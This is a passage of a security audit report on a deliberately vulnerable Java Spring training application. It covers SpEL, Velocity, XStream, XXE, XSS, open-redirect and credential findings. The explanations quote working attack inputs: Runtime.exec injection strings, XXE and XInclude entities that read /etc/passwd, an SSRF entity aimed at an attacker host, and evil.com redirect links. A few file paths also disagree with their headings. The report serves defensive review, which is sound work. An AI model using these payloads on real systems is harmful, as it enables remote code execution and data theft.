- **Explanation**: The `template` request parameter is passed verbatim into `Velocity.evaluate()` with no sanitization, escaping, or restriction. Velocity's default introspection allows an attacker to reach arbitrary Java classes and methods, e.g. `?template=%23set($e=%22e%22);$e.getClass().forName(%22java.lang.Runtime%22).getMethod(%22getRuntime%22,null).invoke(null,null).exec(%22id%22)` executes OS commands as the application user, giving full remote code execution. The endpoint is unauthenticated and reachable via a simple GET request. The fix is to never evaluate user-supplied templates: use fixed templates with user data only injected as context values, or render via a safe template engine with sandboxing/restricted introspector.

## src/main/java/org/joychou/controller/SpEL.java

### [CRITICAL] Remote Code Execution via SpEL Injection (untrusted expression evaluation)
- **File**: `src/main/java/org/joychou/controller/SpEL.java:24-28`
- **CWE**: CWE-917
- **Evidence**:
```java
@RequestMapping("/spel/vuln1")
public String spel_vuln1(String value) {
    ExpressionParser parser = new SpelExpressionParser();
    return parser.parseExpression(value).getValue().toString();
}
```
- **Explanation**: The HTTP request parameter `value` is parsed and evaluated as a SpEL expression with the default `StandardEvaluationContext`, which permits type references, method invocation and constructor calls. An attacker can send `value=T(java.lang.Runtime).getRuntime().exec('...')` (or `T(java.lang.ProcessBuilder).start(...)`) to execute arbitrary OS commands on the server with the application's privileges, leading to full server compromise. The expression result is also returned to the caller, enabling data exfiltration.

### [CRITICAL] Remote Code Execution via SpEL Template Injection
- **File**: `src/main/java/org/joychou/controller/SpEL.java:35-42`
- **CWE**: CWE-917
- **Evidence**:
```java
@RequestMapping("spel/vuln2")
public String spel_vuln2(String value) {
    StandardEvaluationContext context = new StandardEvaluationContext();
    SpelExpressionParser parser = new SpelExpressionParser();
    Expression expression = parser.parseExpression(value, new TemplateParserContext());
    Object x = expression.getValue(context);    // trigger vulnerability point
    return x.toString();   // response
}
```
- **Explanation**: User-controlled input is evaluated as a SpEL template using `TemplateParserContext` and a fully permissive `StandardEvaluationContext`. An attacker submits `value=#{T(java.lang.Runtime).getRuntime().exec('id')}` to achieve arbitrary command execution on the host. The `#{...}` wrapper is required because of the template parser context, as noted in the code comment. Impact: full remote code execution, server takeover, lateral movement.

## src/main/java/org/joychou/controller/URLRedirect.java

### [HIGH] Open redirect via unvalidated `url` parameter (Spring `redirect:` prefix)
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:32-34`
- **CWE**: CWE-601
- **Evidence**:
```java
    @GetMapping("/redirect")
    public String redirect(@RequestParam("url") String url) {
        return "redirect:" + url;
    }
```
- **Explanation**: The user-supplied `url` is concatenated directly into the view name with the `redirect:` prefix, so Spring issues a `302` to any absolute URL supplied by the attacker (e.g. `http://localhost:8080/urlRedirect/redirect?url=https://evil.com/phish`). No whitelist/host validation is applied, enabling phishing and credential-theft redirects that appear to originate from the trusted domain.

### [HIGH] Open redirect via `Location` response header injection
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:42-46`
- **CWE**: CWE-601
- **Evidence**:
```java
    public static void setHeader(HttpServletRequest request, HttpServletResponse response) {
        String url = request.getParameter("url");
        response.setStatus(HttpServletResponse.SC_MOVED_PERMANENTLY); // 301 redirect
        response.setHeader("Location", url);
    }
```
- **Explanation**: The `url` request parameter is placed verbatim into the `Location` header of a 301 response. An attacker can craft a link such as `http://host/urlRedirect/setHeader?url=https://evil.com` to redirect victims to a malicious site. Because it is a 301, browsers cache it, making the abuse persistent. Additionally, CRLF in `url` may allow HTTP response splitting on older/lenient servlet containers.

### [HIGH] Open redirect via `HttpServletResponse.sendRedirect`
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:54-57`
- **CWE**: CWE-601
- **Evidence**:
```java
    public static void sendRedirect(HttpServletRequest request, HttpServletResponse response) throws IOException {
        String url = request.getParameter("url");
        response.sendRedirect(url); // 302 redirect
    }
```
- **Explanation**: Same as above but with a 302: the attacker-controlled `url` is used as the redirect target with no whitelist check (unlike the `/sendRedirect/sec` variant in the same class), allowing redirection to arbitrary external domains for phishing.

### [MEDIUM] Unvalidated internal forward / path traversal via `RequestDispatcher`
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:66-73`
- **CWE**: CWE-22
- **Evidence**:
```java
    public static void forward(HttpServletRequest request, HttpServletResponse response) {
        String url = request.getParameter("url");
        RequestDispatcher rd = request.getRequestDispatcher(url);
        try {
            rd.forward(request, response);
        } catch (Exception e) {
            e.printStackTrace();
        }
    }
```
- **Explanation**: The comment claims this is safe, but the value is not restricted to a fixed path; it is only "relative" in the sense that `getRequestDispatcher` resolves it against the application context. An attacker can supply paths such as `/WEB-INF/web.xml`, `/WEB-INF/classes/...`, or other internal endpoints (including admin-only mappings) to access resources that are not directly reachable via a normal request, since the forward executes with the request's own authentication/authorization context already resolved. The exception is also swallowed and only printed, hiding abuse.

## src/main/java/org/joychou/controller/XSS.java

### [HIGH] Reflected XSS via unescaped request parameter
- **File**: `src/main/java/org/joychou/controller/XSS.java:29`
- **CWE**: CWE-79
- **Evidence**:
```java
@RequestMapping("/reflect")
@ResponseBody
public static String reflect(String xss) {
    return xss;
}
```
- **Explanation**: The user-supplied `xss` parameter is returned verbatim with no output encoding or sanitization. Any request such as `/xss/reflect?xss=<script>alert(document.cookie)</script>` is echoed back into the response body. If the response is rendered as HTML (e.g. via content negotiation to `text/html`, a proxy that reinterprets the body, or a client that embeds the response in a page), the attacker achieves arbitrary script execution in the victim's browser, enabling session/cookie theft and CSRF-style actions. The controller's own documentation confirms the intent as a vulnerable endpoint.

### [HIGH] Stored XSS via unencoded cookie value
- **File**: `src/main/java/org/joychou/controller/XSS.java:42`
- **CWE**: CWE-79
- **Evidence**:
```java
@RequestMapping("/stored/store")
@ResponseBody
public String store(String xss, HttpServletResponse response) {
    Cookie cookie = new Cookie("xss", xss);
    response.addCookie(cookie);
    return "Set param into cookie";
}
```
```java
@RequestMapping("/stored/show")
@ResponseBody
public String show(@CookieValue("xss") String xss) {
    return xss;
}
```
- **Explanation**: The attacker-controlled `xss` parameter is persisted into a cookie without any validation or encoding, and later read back and returned raw by `/xss/stored/show`. The payload `<script>alert(1)</script>` is stored in the victim's cookie and re-emitted on every subsequent request to the show endpoint, giving persistent script execution (stored XSS) once the value is rendered in an HTML context. Additionally, the cookie is created without `HttpOnly`/`Secure` flags, so the injected script can trivially read the cookie value itself.

## src/main/java/org/joychou/controller/XStreamRce.java

### [CRITICAL] Insecure XStream Deserialization Allows Remote Code Execution
- **File**: `src/main/java/org/oychou/controller/XStreamRce.java:27-29`
- **CWE**: CWE-502 (Deserialization of Untrusted Data)
- **Evidence**:
```java
XStream xstream = new XStream(new DomDriver());
xstream.addPermission(AnyTypePermission.ANY); // This will cause all XStream versions to be affected.
xstream.fromXML(xml);
```
- **Explanation**: The endpoint reads an attacker-controlled XML body (`WebUtils.getRequestBody(request)`) and deserializes it with XStream while explicitly granting `AnyTypePermission.ANY`, which removes all type allow-listing. Any gadget chain available on the classpath (e.g. `java.lang.ProcessBuilder`, `javax.script.ScriptEngineManager`, `java.rmi.server.UnicastRemoteObject`, or Spring/JDK gadgets) can be instantiated, yielding unauthenticated remote code execution on the server. The comment claims "update xstream to 1.4.11" is the fix, but 1.4.11 is itself vulnerable to multiple published XStream CVEs (CVE-2021-21341 through CVE-2021-21345, CVE-2021-29505, etc.), and `AnyTypePermission.ANY` re-enables the full attack surface regardless of the library version. Additionally, `DomDriver` does not disable DTD/external entity processing, so XXE (CWE-611) is also possible via a DOCTYPE payload. Fix: use a current XStream (>= 1.4.20) with an explicit `allowTypes`/`addPermission` allow-list, and configure the driver to disallow doctype declarations.

## src/main/java/org/joychou/controller/XXE.java

### [CRITICAL] XML External Entity (XXE) injection in XMLReader parsing
- **File**: `src/main/java/org/joychou/controller/XXE.java:53`
- **CWE**: CWE-611
- **Evidence**:
```java
XMLReader xmlReader = XMLReaderFactory.createXMLReader();
xmlReader.parse(new InputSource(new StringReader(body)));  // parse xml
```
- **Explanation**: The parser is created with default settings, so DTDs and external entities are enabled. An attacker POSTing a body such as `<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>` gets the file contents expanded and (in the DocumentBuilder variant) echoed back in the response, enabling local file disclosure, SSRF to internal hosts, and DoS via entity expansion ("billion laughs").

### [CRITICAL] XXE in SAXBuilder parsing
- **File**: `src/main/java/org/joychou/controller/XXE.java:92`
- **CWE**: CWE-611
- **Evidence**:
```java
SAXBuilder builder = new SAXBuilder();
builder.build(new InputSource(new StringReader(body)));  // cause xxe
```
- **Explanation**: JDOM2 SAXBuilder with default features resolves external entities. Attacker-supplied DOCTYPE with an external entity causes arbitrary local file read / SSRF.

### [CRITICAL] XXE in dom4j SAXReader parsing
- **File**: `src/main/java/org/joychou/controller/XXE.java:129`
- **CWE**: CWE-611
- **Evidence**:
```java
SAXReader reader = new SAXReader();
reader.read(new InputSource(new StringReader(body))); // cause xxe
```
- **Explanation**: dom4j SAXReader without disabling external entities/DOCTYPE allows XXE: file disclosure, SSRF, and entity-expansion DoS.

### [CRITICAL] XXE in SAXParser parsing
- **File**: `src/main/java/org/joychou/controller/XXE.java:166`
- **CWE**: CWE-611
- **Evidence**:
```java
SAXParserFactory spf = SAXParserFactory.newInstance();
SAXParser parser = spf.newSAXParser();
parser.parse(new InputSource(new StringReader(body)), new DefaultHandler());  // parse xml
```
- **Explanation**: Default SAXParserFactory enables external entities; attacker-controlled DOCTYPE yields file read/SSRF.

### [CRITICAL] XXE in Apache Commons Digester parsing
- **File**: `src/main/java/org/joychou/controller/XXE.java:204`
- **CWE**: CWE-611
- **Evidence**:
```java
Digester digester = new Digester();
digester.parse(new StringReader(body));  // parse xml
```
- **Explanation**: Digester with default rules resolves external entities, allowing XXE file disclosure/SSRF.

### [CRITICAL] XXE in DocumentBuilder parsing with reflected output
- **File**: `src/main/java/org/joychou/controller/XXE.java:239`
- **CWE**: CWE-611
- **Evidence**:
```java
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
DocumentBuilder db = dbf.newDocumentBuilder();
InputSource is = new InputSource(request.getInputStream());
Document document = db.parse(is);  // parse xml
...
buf.append(String.format("%s: %s\n", node.getNodeName(), node.getTextContent()));
```
- **Explanation**: Default DocumentBuilderFactory allows DOCTYPE/external entities, and the parsed node text is returned in the HTTP response — a direct, non-blind XXE that discloses arbitrary server files (e.g. /etc/passwd, credentials) to the attacker.

### [CRITICAL] XXE via XInclude in DocumentBuilder
- **File**: `src/main/java/org/joychou/controller/XXE.java:292`
- **CWE**: CWE-611
- **Evidence**:
```java
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
dbf.setXIncludeAware(true);   // 支持XInclude
dbf.setNamespaceAware(true);  // 支持XInclude
DocumentBuilder db = dbf.newDocumentBuilder();
...
Document document = db.parse(is);  // parse xml
```
- **Explanation**: With XInclude enabled, an attacker can supply `<xi:include href="file:///etc/passwd" parse="text"/>` to read local files or reach internal URLs, bypassing DOCTYPE-based protections.

### [HIGH] XInclude-based XXE remains exploitable in the "secured" endpoint
- **File**: `src/main/java/org/joychou/controller/XXE.java:317`
- **CWE**: CWE-611
- **Evidence**:
```java
dbf.setXIncludeAware(true);   // 支持XInclude
dbf.setNamespaceAware(true);  // 支持XInclude
dbf.setFeature("http://apache.org/xml/features/disallow-doctype-decl", true);
dbf.setFeature("http://xml.org/sax/features/external-general-entities", false);
dbf.setFeature("http://xml.org/sax/features/external-parameter-entities", false);
```
- **Explanation**: Disabling DOCTYPE does not stop XInclude. The endpoint is labeled "sec" but still performs external resource inclusion, so `<xi:include href="file:///etc/passwd" parse="text"/>` still discloses local files / triggers SSRF.

### [CRITICAL] XXE in XMLReader obtained from SAXParser
- **File**: `src/main/java/org/joychou/controller/XXE.java:348`
- **CWE**: CWE-611
- **Evidence**:
```java
SAXParserFactory spf = SAXParserFactory.newInstance();
SAXParser saxParser = spf.newSAXParser();
XMLReader xmlReader = saxParser.getXMLReader();
xmlReader.parse(new InputSource(new StringReader(body)));
```
- **Explanation**: Default features allow external entity resolution; attacker-supplied DOCTYPE leads to file disclosure/SSRF.

### [HIGH] XXE in dom4j DocumentHelper.parseText
- **File**: `src/main/java/org/joychou/controller/XXE.java:392`
- **CWE**: CWE-611
- **Evidence**:
```java
DocumentHelper.parseText(body); // parse xml
```
- **Explanation**: dom4j's DocumentHelper uses a default SAXReader; unless the dom4j version is >= 2.1.1 (which disables entities) the parser resolves external entities, allowing XXE file read/SSRF. The code relies solely on the library version for protection.

### [LOW] Internal exception details returned to the client
- **File**: `src/main/java/org/joychou/controller/XXE.java:259`
- **CWE**: CWE-209
- **Evidence**:
```java
} catch (Exception e) {
    e.printStackTrace();
    logger.error(e.toString());
    return e.toString();
}
```
- **Explanation**: Returning the raw exception message to the caller leaks internal implementation details (parser types, stack info) that aid further attack reconnaissance.

## src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java

### [HIGH] XML External Entity (XXE) injection when parsing uploaded OOXML (XLSX) files
- **File**: `src/main/java/org/oychou/controller/othervulns/ooxmlXXE.java:46`
- **CWE**: CWE-611
- **Evidence**:
```java
@PostMapping("/readxlsx")
@ResponseBody
public String ooxml_xxe(MultipartFile file) throws IOException {
    XSSFWorkbook wb = new XSSFWorkbook(file.getInputStream()); // xxe vuln
```
- **Explanation**: The uploaded file's raw bytes are handed directly to `XSSFWorkbook`, which internally parses the OOXML package parts (`[Content_Types].xml`, `xl/workbook.xml`, shared strings, etc.) with a default XML parser that resolves external entities (Apache POI < 3.15 / vulnerable `xmlbeans` + `DocumentBuilderFactory` configuration). An unauthenticated attacker can POST a crafted `.xlsx` (a ZIP containing an XML part with a DOCTYPE declaring an external entity) to `/ooxml/readxlsx` and trigger:
  - **Local file disclosure**: `<!ENTITY xxe SYSTEM "file:///etc/passwd">` — the resolved entity content is stored in a cell and echoed back in the HTTP response body (`sbResult.toString()`), exfiltrating arbitrary server files readable by the application process.
  - **SSRF**: `SYSTEM "http://attacker/..."` causes the server to issue outbound requests to internal-only hosts/ports, allowing internal network scanning and access to cloud metadata endpoints (e.g. `169.254.169.254`).
  - **Denial of service**: entity expansion ("billion laughs") or huge entity payloads can exhaust memory/CPU on the server.
  
  The code performs no hardening (no `DocumentBuilderFactory` with `disallow-doctype-decl`/`external-general-entities=false`, no `XMLConstants.FEATURE_SECURE_PROCESSING`, no `ZipSecureFile`/entity-expansion limits), and the comment itself acknowledges the flaw and the required fix (upgrade POI to ≥ 3.15). The endpoint is reachable without any authentication or authorization check.

## src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java

### [HIGH] XXE (XML External Entity) injection via untrusted XLSX upload parsed by vulnerable xlsx-streamer
- **File**: `src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java:36`
- **CWE**: CWE-611
- **Evidence**:
```java
@PostMapping("/readxlsx")
public void xllx_streamer_xxe(MultipartFile file) throws IOException {
    StreamingReader.builder().open(file.getInputStream());
}
```
- **Explanation**: The uploaded file's raw bytes are handed directly to `StreamingReader` (monitorjbl xlsx-streamer) without any validation or hardening. In versions prior to 2.1.0, the underlying XML parser (SAX/DOM via `javax.xml`) does not disable DTD processing and external entity resolution, so an attacker can upload a crafted `.xlsx` (a ZIP containing a `xl/workbook.xml` with an external entity) that references local files (`file:///etc/passwd`) or remote URLs. When the workbook is parsed, the entity is resolved, allowing arbitrary local file disclosure (and potential SSRF/out-of-band exfiltration via parameter entities). The class comment itself confirms the fix requires upgrading xlsx-streamer to 2.1.0+, meaning the dependency in use is vulnerable. The same flaw is reproduced in the `main` method at line 41.

## src/main/java/org/joychou/security/WebSecurityConfig.java

### [HIGH] Hardcoded default credentials with plaintext password storage
- **File**: `src/main/java/org/oychou/security/WebSecurityConfig.java:110`
- **CWE**: CWE-798
- **Evidence**:
```java
    @Autowired
    public void configureGlobal(AuthenticationManagerBuilder auth) throws Exception {
        auth
                .inMemoryAuthentication()
                .withUser("joychou").password("joychou123").roles("USER").and()
                .withUser("admin").password("admin123").roles("USER", "ADMIN");
    }
```
- **Explanation**: The in-memory user store is populated with fixed, well-known usernames and passwords (`joychou/joychou123`, `admin/admin123`), and no `PasswordEncoder` is configured, so Spring Security uses `NoOpPasswordEncoder` and stores/verifies the passwords in cleartext. These accounts are granted access to every endpoint protected by `anyRequest().authenticated()`, and the `admin` account additionally holds the `ADMIN` role. Anyone who obtains the source code (or guesses the trivial values) can authenticate and, if the deployment relies on these accounts, gain administrative access to the application. Credentials should come from a secret store/environment and be encoded with `BCryptPasswordEncoder`.

## src/main/resources/logback-online.xml

### [MEDIUM] JMX configurator exposes mutable logging configuration without access control
- **File**: `src/main/resources/logback-online.xml:11`
- **CWE**: CWE-284 (Improper Access Control) / CWE-306 (Missing Authentication for Critical Function)
- **Evidence**:
```
    11      <jmxConfigurator/>
```
- **Explanation**: `<jmxConfigurator/>` registers Logback's `ch.qos.logback.classic.jmx.JMXConfigurator` MBean, which allows any JMX client to reconfigure the running application at runtime: change root/appender log levels, attach new appenders (e.g. writing logs to arbitrary files or network destinations), or alter encoder patterns. If the JVM is started with JMX remote access enabled (`-Dcom.sun.management.jmxremote.port=...`, common in containerized/cloud deployments), or if the platform exposes the JMX RMI registry, an attacker who can reach that port can silently disable audit logging or redirect log output to exfiltrate sensitive data, without needing any application credentials. The MBean is also reachable by any local user/process permitted to attach to the JVM. Mitigation: remove `<jmxConfigurator/>` from production profiles, or restrict JMX to authenticated, TLS-protected local access (e.g. `com.sun.management.jmxremote.authenticate=true`, `ssl=true`, `password.file`/`access.file` with restrictive permissions) and bind to loopback only.

### [LOW] ANSI escape sequence injection into console output (Jansi enabled)
- **File**: `src/main/resources/logback-online.xml:3`
- **CWE**: CWE-150 (Improper Neutralization of Escape, Meta, or Control Sequences)
- **Evidence**:
```
     3          <withJansi>true</withJansi>
     5              <pattern>[%thread] %highlight(%-5level) %cyan(%logger{15}) - %msg %n</pattern>
```
- **Explanation**: With `withJansi` enabled, Logback renders ANSI escape sequences into the console stream. User-controlled data that ends up in log messages (e.g. usernames, request parameters, headers) is emitted verbatim, so an attacker can inject raw escape sequences such as `\u001b[2J` (clear screen), `\u001b[31m` (color change) or cursor-movement sequences. In terminals, CI dashboards, or log viewers that interpret ANSI codes, this allows hiding or forging log lines, spoofing severity/level text, or manipulating terminal state to obscure malicious activity. Mitigation: sanitize control characters from logged values (strip non-printable characters) before logging, and/or disable Jansi (`<withJansi>false</withJansi>`) in environments where logs are consumed by non-terminal viewers.
